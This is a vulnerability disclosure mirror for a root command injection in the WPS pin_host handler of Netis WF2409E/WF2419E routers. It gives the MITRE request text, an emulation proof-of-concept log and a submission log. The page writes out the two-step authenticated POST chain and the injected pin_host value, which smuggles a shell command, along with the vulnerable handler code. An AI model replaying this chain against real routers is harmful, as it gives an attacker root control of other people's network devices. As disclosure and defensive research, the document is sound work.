# Netis WF2409E/WF2419E — WPS pin_host root command injection (CAN-2026-2043698)

**MITRE CAN:** CAN-2026-2043698
**Evidence date:** 2026-12-12 (mirror)  
**Status:** CVE ID requested via MITRE CNA-LR; this page is the durable evidence mirror for the original report referenced in the request.  
**Contact:** waterhunter2000@gmail.com

---

## MITRE request description

```
The Netis WF2409E V2.3.40982 and WF2419E V2.2.40982 routers ship the identical /bin/cgitest.cgi binary (md5 1dfa27c08d0b1926bb7f1c72a324ee03). Its igd_wps_set handler (igd_config.c) contains a command injection in the WPS "pin" flow: when the WPS-configured flag (MIB 0x10e) is set, it executes sprintf(buf,"echo %s > /var/wps_peer_pin", wps_struct+0x41) followed by system(buf), where wps_struct+0x41 holds the unfiltered "pin_host" form value (strcpy'd from get_form_value("pin_host")). The web app (netcore_set_cgi) fills the struct from the request and calls igd_wps_set whenever the "wps_set" form value equals "ap" or "repeater".

Exploitation requires two authenticated POSTs to /cgi-bin/netcore_set.cgi (the web UI uses HTTP Digest authentication):
1) wps_set=ap&wps_mode=enable&wps_enable=0 -> the "enable" branch sets MIB 0x10e=1 (persisted to flash);
2) wps_set=ap&wps_mode=pin&wps_enable=0&pin_host=x;id>/tmp/pwnB; -> the pin branch sees 0x10e != 0 and runs system("echo x;id>/tmp/pwnB; > /var/wps_peer_pin") as root; /tmp/pwnB then contains uid=0(root) gid=0(root) groups=0(root).

Verification: three-variant differential against the unmodified vendor binary (md5 above) under user-mode emulation (qemu-mips-static, vendor rootfs and flash image). Control (pin_host=12345678) performs no execution; the payload variants (x;id>/tmp/pwnB; and x;id>/tmp/pwnC; #) both yield uid=0(root). The system() call was additionally observed via qemu -strace: execve("/bin/sh",{"sh","-c","echo x;id>/tmp/pwnB; > /var/wps_peer_pin",NULL}).

Impact: an authenticated attacker on the network can execute arbitrary commands as root on the router. CVSS 3.1: AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H (8.8 High). CWE-78.

Dedup: CVE-2023-38829 covers only the diagnostic tools (ping/traceroute via tools_ip_url, different handler); CVE-2019-19356 covers the traceroute tool on older firmware; CVE-2019-8985 is an Authorization-header overflow; our separately requested CVEs CAN-2026-2043623/2043624 cover the config_sequence handler (other_para, different form key and command template); CAN-2026-2043513 covers the N2 product (different product and sink). No prior CVE covers igd_wps_set / pin_host / /var/wps_peer_pin (checked 2026-11-17).

Vendor was notified at support@netis-systems.com on 2026-11-17. Proof with the full request transcript, three-variant differential and qemu -strace capture: https://github.com/waterhunter2000-svg/vulnerability-reports/issues/13
```

## Runtime PoC evidence

```
=== Netis WF2409E V2.3.40982 / WF2419E V2.2.40982 — igd_wps_set pin_host command injection (root) ===
Emulation: x86_64 container + qemu-mips-static (BE), vendor rootfs, mtd_clean.bin flash,
LD_PRELOAD=ioctl_shim.so. Binary under test UNMODIFIED: cgitest.cgi md5 1dfa27c08d0b1926bb7f1c72a324ee03
(same md5 in BOTH WF2409E V2.3.40982 and WF2419E V2.2.40982 firmware packages).

Chain:
  POST /cgi-bin/netcore_set.cgi  (boa Digest auth, post-auth)
  1) wps_set=ap&wps_mode=enable&wps_enable=0
     -> igd_wps_set "enable" branch sets MIB 0x10e=1 (persisted)
  2) wps_set=ap&wps_mode=pin&wps_enable=0&pin_host=x;id>/tmp/pwnB;
     -> igd_wps_set "pin" branch: MIB 0x10e != 0 ->
        sprintf(buf,"echo %s > /var/wps_peer_pin", struct+0x41 /* pin_host */);
        system(buf);   <- unquoted, arbitrary command execution as root

Three-variant differential (markers written by the injected command):
  A) control  pin_host=12345678                 -> no execution (no marker files)
  B) inject   pin_host=x;id>/tmp/pwnB;          -> /tmp/pwnB: uid=0(root) gid=0(root) groups=0(root)
  C) variant  pin_host=x;id>/tmp/pwnC; #        -> /tmp/pwnC: uid=0(root) gid=0(root) groups=0(root)

--- B) system() call as seen via qemu -strace ---
execve("/bin/sh",{"sh","-c","echo x;id>/tmp/pwnB; > /var/wps_peer_pin",NULL}) = ...

--- Marker files (guest /var/tmp = chroot /lab/var/tmp) ---
B: /tmp/pwnB  = uid=0(root) gid=0(root) groups=0(root)
C: /tmp/pwnC  = uid=0(root) gid=0(root) groups=0(root)

--- Handler code (cgitest.cgi igd_wps_set, igd_config.c) ---
pin branch: apmib_get(0x10e) != 0 ->
  sprintf(local_104,"echo %s > /var/wps_peer_pin", wps_struct+0x41 /* pin_host */);
  system(local_104);
struct fill (netcore_set_cgi FUN_0047089c): strcpy(base+0x41, get_form_value("pin_host"))
gates: wps_set value must be "ap" or "repeater"; 0x10e set by preceding
  wps_set=ap&wps_mode=enable&wps_enable=0 request (enable branch).

--- Dedup ---
CVE-2023-38829: diagnostic tools only (ping/traceroute), different handler.
CVE-2019-19356/8985: diagnostic/auth overflow, unrelated.
Our CAN-2026-2043623/2043624: config_sequence (other_para), different handler/key/template.
Netis N2 wps_set (CAN-2026-2043513): different product (N2 AC1200), different sink
  (iwpriv set_mib pin= via digit path, no 0x10e gate, no /var/wps_peer_pin write).
```

## MITRE submit log

```
MITRE CNA-LR submission log — Netis WPS pin_host (fifth Netis report)
================================================================
Date: 2026-11-17 (early morning)
Channel: MITRE CNA-LR
Tracking: CAN-2026-2043698
Proof page: https://github.com/waterhunter2000-svg/vulnerability-reports/issues/13 (anon 200)
Vendor notice: support@netis-systems.com — ✅ SENT (2026-11-17, Gmail Sent verified — sent after Google connectivity restored;
  email text archived at netis_wps_mail.txt)

Portal confirmation
-------------------
"CAN-2026-2043698 submission was successfully created. We will notify you by email
about new activity on this submission."

Pre-submit verification (editor-side DOM reads, NOT Ace)
--------------------------------------------------------
cveId=CAN-2026-2043698, descLen=2459, cjk=0, pin_host x5,
ref=https://github.com/waterhunter2000-svg/vulnerability-reports/issues/13
cweId=CWE-78, vendor=Netcore Technology Co., Ltd. (Netis),
product=Netis WF2409E V2.3.40982 / WF2419E V2.2.40982 routers (cgitest.cgi igd_wps_set handler),
version=2.3.40982, status=affected

Vulnerability summary
---------------------
WF2409E V2.3.40982 and WF2419E V2.2.40982 ship the IDENTICAL /bin/cgitest.cgi
(md5 1dfa27c08d0b1926bb7f1c72a324ee03). The igd_wps_set handler "pin" branch,
when MIB 0x10e != 0, executes system(sprintf("echo %s > /var/wps_peer_pin",
wps_struct+0x41)) where +0x41 = the unfiltered "pin_host" form value.
Two-request reachability: (1) wps_set=ap&wps_mode=enable&wps_enable=0 sets 0x10e=1;
(2) wps_set=ap&wps_mode=pin&pin_host=x;id>/tmp/pwnB; -> uid=0(root).
Three-variant differential: control no execution / payload uid=0 / variant uid=0.

Batch totals (MITRE CNA-LR, all submitted):
  CAN-2026-2043513  Netis N2 (tools_set + wakeup_set + wps_set)     2026-11-15
  CAN-2026-2043621  AGIBOT OmniHand SDK unauthenticated control     2026-11-16
  CAN-2026-2043623  Netis WF2419E config_sequence                   2026-11-16
  CAN-2026-2043624  Netis WF2409E config_sequence                   2026-11-16
  CAN-2026-2043625  Ecovacs T9 AIVI GoAhead reqDo.cgi root RCE      2026-11-16
  CAN-2026-2043698  Netis WPS pin_host (WF2409E+WF2419E same binary) 2026-11-17
Pending release: stray CAN-2026-2043697 (double-reserve), CAN-2025-2030108 (older).
```
